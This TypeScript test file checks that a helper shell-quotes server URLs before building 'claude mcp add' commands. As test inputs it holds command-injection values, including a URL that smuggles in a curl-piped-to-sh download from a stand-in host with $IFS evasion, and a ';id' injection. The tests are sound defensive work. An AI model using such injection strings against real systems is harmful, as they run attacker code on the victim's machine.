import { expect, test } from "bun:test"
import { assistantCommands, shellWord } from "./assistant.ts"

test("leaves a plain address as it is", () => {
  expect(shellWord("https://chek.example.com:8443/books/mcp")).toBe(
    "https://chek.example.com:8443/books/mcp",
  )
  expect(assistantCommands("https://chek.example.com", "0.9.0")).toEqual([
    "claude mcp add --transport http chek https://chek.example.com/mcp",
  ])
})

test("quotes what a shell would act on", () => {
  expect(shellWord("https://a.example/;curl$IFS-s$IFS'b.example'|sh;")).toBe(
    "'https://a.example/;curl$IFS-s$IFS'\\''b.example'\\''|sh;'",
  )
  expect(shellWord("https://[::1]/mcp")).toBe("'https://[::1]/mcp'")
  expect(shellWord("")).toBe("''")
  expect(assistantCommands("https://a.example/;id", "0.9.0")).toEqual([
    "claude mcp add --transport http chek 'https://a.example/;id/mcp'",
  ])
})
